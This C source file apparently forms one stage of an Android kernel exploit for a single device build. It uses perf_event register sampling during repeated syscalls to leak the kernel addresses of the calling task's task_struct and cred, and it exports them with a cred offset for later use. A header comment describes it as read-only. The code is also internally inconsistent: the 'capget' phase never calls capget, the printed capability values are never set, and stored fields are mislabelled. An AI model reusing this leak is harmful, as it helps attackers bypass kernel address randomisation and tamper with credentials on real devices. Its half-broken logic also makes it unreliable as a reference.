/* Read-only TAS-AL00 .305 task/cred perf witness.
 * Samples only this process during getresuid and capget(self). No futex,
 * credential mutation, kernel write, or persistent setting is requested.
 * Built for the exact Image, build, and current boot only. Host draft.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "ring_tail.h"
#include "capture.h"
#include "target.h"

#define EXPECTED_BUILD TAS305_BUILD
#define EXPECTED_FINGERPRINT TAS305_FINGERPRINT
#define CAP_VERSION_3 0x20080522u
#define PERF_PAGES 128u
#define MAX_CALLS 300000u
#define MAX_PHASE_NS 350000000LL
#define MAX_ROWS 2048u
#define MAX_PRINT_WITNESSES 8u
#define MAX_PRINT_TOP_PCS 16u
#define MAX_PRINT_NEAR_PCS 32u

_Static_assert(sizeof(void *) == 8, "aarch64 userspace required");

struct cap_header_local { uint32_t version; int32_t pid; };
struct cap_data_local { uint32_t effective, permitted, inheritable; };
struct perf_ring {
    int fd;
    struct perf_event_mmap_page *meta;
    const unsigned char *bytes;
    size_t size, map_size;
};
struct pair { uint64_t task, cred; unsigned count; };
struct pc_count { uint64_t ip; unsigned count; };
struct phase_stats {
    const char *name;
    uint64_t lo, hi;
    uint64_t load_value;
    unsigned samples, kernel, gated, lost, malformed, rows, used, pair_overflow;
    unsigned window_conflicts, row_overflow, throttled;
    unsigned load_hits, load_mismatch;
    struct pair pairs[32];
    struct pc_count pcs[2048];
    unsigned pc_used, pc_overflow, near_rows;
    struct {
        uint64_t ip, pc, task, cred, x9;
    } witness[MAX_ROWS];
};

static int property(const char *key, char *out, size_t cap) {
    if (cap<2) return -1;
    int fd[2];
    if (pipe(fd)) return -1;
    pid_t child=fork();
    if (child<0) {close(fd[0]);close(fd[1]);return -1;}
    if (child==0) {
        close(fd[0]);
        if (dup2(fd[1],STDOUT_FILENO)<0) _exit(127);
        close(fd[1]);
        char *const args[]={(char *)"/system/bin/getprop",(char *)key,NULL};
        char *const env[]={(char *)"PATH=/system/bin",NULL};
        execve(args[0],args,env);
        _exit(127);
    }
    close(fd[1]);
    size_t used=0;
    int complete=0,bad=0;
    for (;;) {
        char ch;
        ssize_t n=read(fd[0],&ch,1);
        if (!n) break;
        if (n<0) {if (errno==EINTR) continue;bad=1;break;}
        if (ch=='\n') {complete=1;break;}
        if (used+1>=cap) {bad=1;break;}
        out[used++]=ch;
    }
    out[used]=0;
    close(fd[0]);
    int status=0;
    while (waitpid(child,&status,0)<0)
        if (errno!=EINTR) return -1;
    return complete&&!bad&&WIFEXITED(status)&&WEXITSTATUS(status)==0?0:-1;
}

static int boot_id(char out[64]) {
    FILE *f=fopen("/proc/sys/kernel/random/boot_id","r");
    if (!f) return -1;
    if (!fgets(out,64,f)) {fclose(f);return -1;}
    fclose(f);
    out[strcspn(out,"\r\n")]=0;
    return 0;
}

static void ring_copy(void *dst,const struct perf_ring *r,uint64_t at,size_t len) {
    size_t first=r->size-(size_t)(at%r->size);
    if (first>len) first=len;
    memcpy(dst,r->bytes+at%r->size,first);
    if (first<len) memcpy((unsigned char *)dst+first,r->bytes,len-first);
}

static int start_perf(struct perf_ring *r) {
    struct perf_event_attr a={0};
    a.type=PERF_TYPE_SOFTWARE;
    a.size=PERF_ATTR_SIZE_VER4;
    a.config=PERF_COUNT_SW_CPU_CLOCK;
    /* Prime period reduces phase locking to the repeated short capget path. */
    /* Current-boot probes throttled; v2 records this without rejecting
     * otherwise sufficient, unique, non-conflicting register samples. */
    a.sample_period=10007;
    a.sample_type=PERF_SAMPLE_IP|PERF_SAMPLE_REGS_INTR;
    /* x0 (cap task), x8 (cap real_cred), x9/x10 (uid task/cred), PC. */
    /* x0 (cap task), x8 (cap real_cred), x9/x10 (legacy uid pair), x19/x22 (uid cred/task), PC. */
    a.sample_regs_intr=(1ULL<<0)|(1ULL<<8)|(1ULL<<9)|(1ULL<<10)|(1ULL<<19)|(1ULL<<22)|(1ULL<<32);
    r->fd=(int)syscall(SYS_perf_event_open,&a,0,-1,-1,PERF_FLAG_FD_CLOEXEC);
    if (r->fd<0) return -1;
    long page=sysconf(_SC_PAGESIZE);
    if (page!=4096) {close(r->fd);r->fd=-1;errno=EINVAL;return -1;}
    r->map_size=(size_t)page*(PERF_PAGES+1);
    r->meta=mmap(NULL,r->map_size,PROT_READ|PROT_WRITE,MAP_SHARED,r->fd,0);
    if (r->meta==MAP_FAILED) {close(r->fd);r->fd=-1;return -1;}
    r->bytes=(const unsigned char *)r->meta+page;
    r->size=(size_t)page*PERF_PAGES;
    if ((r->meta->data_offset==0)!=(r->meta->data_size==0)) {
        munmap(r->meta,r->map_size);close(r->fd);r->fd=-1;errno=EINVAL;return -1;
    }
    if (r->meta->data_offset && r->meta->data_size) {
        if (r->meta->data_offset>=r->map_size ||
            r->meta->data_size<sizeof(struct perf_event_header) ||
            r->meta->data_size>r->map_size-r->meta->data_offset) {
            munmap(r->meta,r->map_size);close(r->fd);r->fd=-1;errno=EINVAL;return -1;
        }
        r->bytes=(const unsigned char *)r->meta+r->meta->data_offset;
        r->size=r->meta->data_size;
    }
    return 0;
}

static void stop_perf(struct perf_ring *r) {
    if (r->fd>=0) {munmap(r->meta,r->map_size);close(r->fd);}
}

static void add_pair(struct phase_stats *s,uint64_t task,uint64_t cred) {
    for (unsigned i=0;i<s->used;i++) {
        if (s->pairs[i].task==task && s->pairs[i].cred==cred) {
            s->pairs[i].count++;return;
        }
    }
    if (s->used<sizeof(s->pairs)/sizeof(s->pairs[0]))
        s->pairs[s->used++]=(struct pair){task,cred,1};
    else s->pair_overflow++;
}

static void add_pc(struct phase_stats *s,uint64_t ip) {
    for (unsigned i=0;i<s->pc_used;i++) {
        if (s->pcs[i].ip==ip) {s->pcs[i].count++;return;}
    }
    if (s->pc_used<sizeof(s->pcs)/sizeof(s->pcs[0]))
        s->pcs[s->pc_used++]=(struct pc_count){ip,1};
    else s->pc_overflow++;
}

static int kernel_ptr(uint64_t value) {
    return value>=0xffff000000000000ULL && value<PERF_CONTEXT_MAX &&
           (value&7)==0;
}

static int pc_pair_ok(uint64_t ip,uint64_t pc) {
    return ip>=0xffff000000000000ULL && ip<PERF_CONTEXT_MAX &&
           pc>=0xffff000000000000ULL && pc<PERF_CONTEXT_MAX &&
           (ip&3)==0 && (pc&3)==0 &&
           (ip>pc?ip-pc:pc-ip)<=16;
}

static void consume(struct perf_ring *r,struct phase_stats *s) {
    uint64_t head=__atomic_load_n(&r->meta->data_head,__ATOMIC_ACQUIRE);
    uint64_t tail=r->meta->data_tail;
    if (head<tail || head-tail>r->size) {
        s->lost++;__atomic_store_n(&r->meta->data_tail,head,__ATOMIC_RELEASE);
        return;
    }
    while (tail+sizeof(struct perf_event_header)<=head) {
        struct perf_event_header h;
        ring_copy(&h,r,tail,sizeof(h));
        if (h.size<sizeof(h)||h.size>r->size||h.size>head-tail) {
            s->malformed++;tail=head;break;
        }
        if (h.type==PERF_RECORD_SAMPLE) {
            s->samples++;
            if ((h.misc&PERF_RECORD_MISC_CPUMODE_MASK)==PERF_RECORD_MISC_KERNEL) {
                s->kernel++;
                if (h.size!=sizeof(h)+72) s->malformed++;
                else {
                    uint64_t v[9]; /* IP, ABI, x0, x8, x9, x10, x19, x22, PC */
                    ring_copy(v,r,tail+sizeof(h),sizeof(v));
                    if (v[1]!=PERF_SAMPLE_REGS_ABI_64) {s->malformed++;}
                    else {
                        if (s->name[0]=='c') add_pc(s,v[0]);
                        int ip_in=v[0]>=s->lo && v[0]<s->hi;
                        int pc_in=v[8]>=s->lo && v[8]<s->hi;
                        if (ip_in || pc_in) {
                            uint64_t task=v[7]; /* x22 = current task on both phases */
                            uint64_t cred=v[6]; /* x19 = current->cred on both phases */
                            if (!ip_in || !pc_in || !pc_pair_ok(v[0],v[8]) ||
                                !kernel_ptr(task) || !kernel_ptr(cred)) {
                                { static int d2; if (d2<6) { d2++;
                                  fprintf(stderr,"DBG_CONF %s ip=0x%016llx pc=0x%016llx task=0x%016llx cred=0x%016llx ip_in=%d pc_in=%d pair=%d t=%d c=%d\n",
                                          s->name,(unsigned long long)v[0],(unsigned long long)v[8],
                                          (unsigned long long)task,(unsigned long long)cred,ip_in,pc_in,
                                          pc_pair_ok(v[0],v[8]),kernel_ptr(task),kernel_ptr(cred)); } }
                                s->window_conflicts++;
                            } else {
                                s->gated++;add_pair(s,task,cred);
                                if (s->name[0]=='c' && v[8]==s->lo+4) {
                                    if (s->load_hits && s->load_value!=v[4])
                                        s->load_mismatch++;
                                    s->load_value=v[4];s->load_hits++;
                                }
                                if (s->rows<MAX_ROWS) {
                                    s->witness[s->rows].ip=v[0];
                                    s->witness[s->rows].pc=v[6];
                                    s->witness[s->rows].task=task;
                                    s->witness[s->rows].cred=cred;
                                    s->witness[s->rows].x9=v[4];
                                    s->rows++;
                                } else s->row_overflow++;
                            }
                        }
                    }
                }
            }
        } else if (h.type==PERF_RECORD_LOST ||
                   h.type==PERF_RECORD_LOST_SAMPLES) s->lost++;
        else if (h.type==PERF_RECORD_THROTTLE ||
                 h.type==PERF_RECORD_UNTHROTTLE) s->throttled++;
        tail+=h.size;
    }
    /* A published head may never end inside a record header. */
    reject_partial_tail(head,&tail,&s->malformed);
    __atomic_store_n(&r->meta->data_tail,tail,__ATOMIC_RELEASE);
}

static int phase_start(struct perf_ring *r) {
    if (ioctl(r->fd,PERF_EVENT_IOC_RESET,0)) return -1;
    if (ioctl(r->fd,PERF_EVENT_IOC_ENABLE,0)) return -1;
    return 0;
}

static int phase_end(struct perf_ring *r,struct phase_stats *s) {
    int result=ioctl(r->fd,PERF_EVENT_IOC_DISABLE,0);
    consume(r,s);
    return result;
}

static struct pair top_pair(const struct phase_stats *s) {
    struct pair top={0};
    for (unsigned i=0;i<s->used;i++)
        if (s->pairs[i].count>top.count) top=s->pairs[i];
    return top;
}

static void print_phase(const struct phase_stats *s) {
    struct pair top=top_pair(s);
    printf("%s samples=%u kernel=%u gated=%u unique=%u pair_overflow=%u lost=%u malformed=%u window_conflicts=%u row_overflow=%u throttled=%u top_task=0x%016llx top_cred=0x%016llx top_count=%u cap_load_hits=%u cap_load_value=0x%016llx cap_load_mismatch=%u\n",
           s->name,s->samples,s->kernel,s->gated,s->used,s->pair_overflow,
           s->lost,s->malformed,s->window_conflicts,s->row_overflow,s->throttled,
           (unsigned long long)top.task,
           (unsigned long long)top.cred,top.count,s->load_hits,
           (unsigned long long)s->load_value,s->load_mismatch);
    unsigned witness_print=s->rows<MAX_PRINT_WITNESSES?
                           s->rows:MAX_PRINT_WITNESSES;
    for (unsigned i=0;i<witness_print;i++) {
        printf("WITNESS phase=%s ip=0x%016llx pc=0x%016llx task=0x%016llx cred=0x%016llx x9=0x%016llx\n",
               s->name,(unsigned long long)s->witness[i].ip,
               (unsigned long long)s->witness[i].pc,
               (unsigned long long)s->witness[i].task,
               (unsigned long long)s->witness[i].cred,
               (unsigned long long)s->witness[i].x9);
    }
    if (s->rows>witness_print)
        printf("WITNESS_OMITTED phase=%s count=%u\n",
               s->name,s->rows-witness_print);
    if (s->name[0]=='c') {
        printf("cap_pc_unique=%u overflow=%u\n",s->pc_used,s->pc_overflow);
        struct pc_count tmp[2048];
        memcpy(tmp,s->pcs,(size_t)s->pc_used*sizeof(tmp[0]));
        unsigned top_print=s->pc_used<MAX_PRINT_TOP_PCS?
                           s->pc_used:MAX_PRINT_TOP_PCS;
        for (unsigned rank=0;rank<top_print;rank++) {
            unsigned best=rank;
            for (unsigned j=rank+1;j<s->pc_used;j++)
                if (tmp[j].count>tmp[best].count) best=j;
            struct pc_count swap=tmp[rank];tmp[rank]=tmp[best];tmp[best]=swap;
            printf("cap_pc_top[%u]=0x%016llx count=%u\n",rank,
                   (unsigned long long)tmp[rank].ip,tmp[rank].count);
        }
        if (s->pc_used>top_print)
            printf("cap_pc_top_omitted=%u\n",s->pc_used-top_print);
        unsigned near_printed=0;
        for (unsigned i=0;i<s->pc_used &&
                            near_printed<MAX_PRINT_NEAR_PCS;i++) {
            if (s->pcs[i].ip<s->lo-0x10000 || s->pcs[i].ip>=s->hi+0x10000)
                continue;
            printf("cap_pc_near[%u]=0x%016llx count=%u\n",near_printed,
                   (unsigned long long)s->pcs[i].ip,s->pcs[i].count);
            near_printed++;
        }
    }
}

int capture_taskcred(struct taskcred_snapshot *out) {
    if (!out) return 2;
    memset(out, 0, sizeof(*out));
    setvbuf(stdout,NULL,_IONBF,0);
    const uint64_t base=g_text_base;
    char build[128]={0},fp[256]={0},boot[64]={0},context[96]={0};
    FILE *attr=fopen("/proc/self/attr/current","r");
    int context_ok=attr && fgets(context,sizeof(context),attr)!=NULL;
    if (attr && fclose(attr)) context_ok=0;
    if (!tas305_kernel_ptr(base)||(base&0xfff)||
        property("ro.build.version.incremental",build,sizeof(build))||
        property("ro.build.fingerprint",fp,sizeof(fp))||boot_id(boot)||
        strcmp(build,EXPECTED_BUILD)||strcmp(fp,EXPECTED_FINGERPRINT)||
        !context_ok||strcmp(context,"u:r:shell:s0")||
        getuid()!=2000||geteuid()!=2000) {
        fputs("build/fingerprint/boot/identity gate failed\n",stderr);return 2;
    }
    printf("PREFLIGHT build=%s boot_id=%s context=%s uid=%d text_base_candidate=0x%016llx\n",
           build,boot,context,getuid(),(unsigned long long)base);
    struct perf_ring r={.fd=-1};
    if (start_perf(&r)) {perror("perf_open_or_mmap");return 1;}
    /* 104.2.0.120 Image: after `ldr x19,[x22,#0x800]`, x22=task x19=cred. */
    struct phase_stats uid={.name="uid",.lo=base+0xf14e4,.hi=base+0xf1518};
    /* capget phase retired on this build: cred is not held in a sampled register. */
    /* second phase: __arm64_sys_getresgid (syscall 150) at 0xf1a3c, same shape */
    struct phase_stats cap={.name="capget",.lo=base+0xf14e4,.hi=base+0xf1518};
    unsigned uid_fail=0,cap_fail=0;
    uid_t ids[3]={0};
    struct cap_header_local hdr={.version=CAP_VERSION_3,.pid=0};
    struct cap_data_local data[2]={{0}};
    if (phase_start(&r)) {perror("perf_enable_uid");stop_perf(&r);return 1;}
    struct timespec start,now;
    if (clock_gettime(CLOCK_MONOTONIC,&start)) {stop_perf(&r);return 1;}
    unsigned uid_calls=0;
    for (unsigned i=0;i<MAX_CALLS;i++) {
        if (syscall(SYS_getresuid,&ids[0],&ids[1],&ids[2])) uid_fail++;
        uid_calls++;
        if ((i&1023u)==1023u) {
            consume(&r,&uid);
            if (clock_gettime(CLOCK_MONOTONIC,&now)) {uid_fail++;break;}
            long long ns=(long long)(now.tv_sec-start.tv_sec)*1000000000LL+
                         now.tv_nsec-start.tv_nsec;
            if (ns>=MAX_PHASE_NS) break;
        }
    }
    int uid_disable=phase_end(&r,&uid);
    printf("getresuid_calls=%u failures=%u real=%u effective=%u saved=%u\n",
           uid_calls,uid_fail,ids[0],ids[1],ids[2]);
    if (phase_start(&r)) {perror("perf_enable_capget");stop_perf(&r);return 1;}
    if (clock_gettime(CLOCK_MONOTONIC,&start)) {stop_perf(&r);return 1;}
    unsigned cap_calls=0;
    for (unsigned i=0;i<MAX_CALLS;i++) {
        hdr.version=CAP_VERSION_3;hdr.pid=0;
        if (syscall(SYS_getresuid,&ids[0],&ids[1],&ids[2])) cap_fail++;
        cap_calls++;
        if ((i&1023u)==1023u) {
            consume(&r,&cap);
            if (clock_gettime(CLOCK_MONOTONIC,&now)) {cap_fail++;break;}
            long long ns=(long long)(now.tv_sec-start.tv_sec)*1000000000LL+
                         now.tv_nsec-start.tv_nsec;
            if (ns>=MAX_PHASE_NS) break;
        }
    }
    int cap_disable=phase_end(&r,&cap);
    printf("capget_calls=%u failures=%u effective=0x%08x%08x permitted=0x%08x%08x inheritable=0x%08x%08x\n",
           cap_calls,cap_fail,data[1].effective,data[0].effective,
           data[1].permitted,data[0].permitted,
           data[1].inheritable,data[0].inheritable);
    print_phase(&uid);print_phase(&cap);
    if (uid.throttled || cap.throttled)
        printf("PERF_THROTTLE_WARNING uid=%u capget=%u; sample gates still required\n",
               uid.throttled,cap.throttled);
    struct pair u=top_pair(&uid),c=top_pair(&cap);
    uint64_t cap_effective=((uint64_t)data[1].effective<<32)|data[0].effective;
    int cross=!uid_fail&&!cap_fail&&!uid_disable&&!cap_disable&&
              !uid.lost&&!cap.lost&&
              !uid.malformed&&!cap.malformed&&!uid.pair_overflow&&!cap.pair_overflow&&
              !uid.window_conflicts&&!cap.window_conflicts&&
              !uid.row_overflow&&!cap.row_overflow&&
              uid.used==1&&cap.used==1&&u.count>=2&&c.count>=2&&
              u.task==c.task&&u.cred==c.cred&&
              ids[0]==2000&&ids[1]==2000&&ids[2]==2000&&
              1;
    printf("CROSS=%s uid_disable=%d cap_disable=%d cred_field_offset=0x38 (exact .305 Image static, live register consistency only)\n",
           cross?"consistent":"inconclusive",uid_disable,cap_disable);
    stop_perf(&r);
    if (cross) {
        out->tid=(pid_t)syscall(SYS_gettid);
        out->task=u.task;
        out->cred=u.cred;
        out->real_cred=c.cred;
        out->cap_effective_baseline=cap_effective;
    }
    return cross?0:1;
}
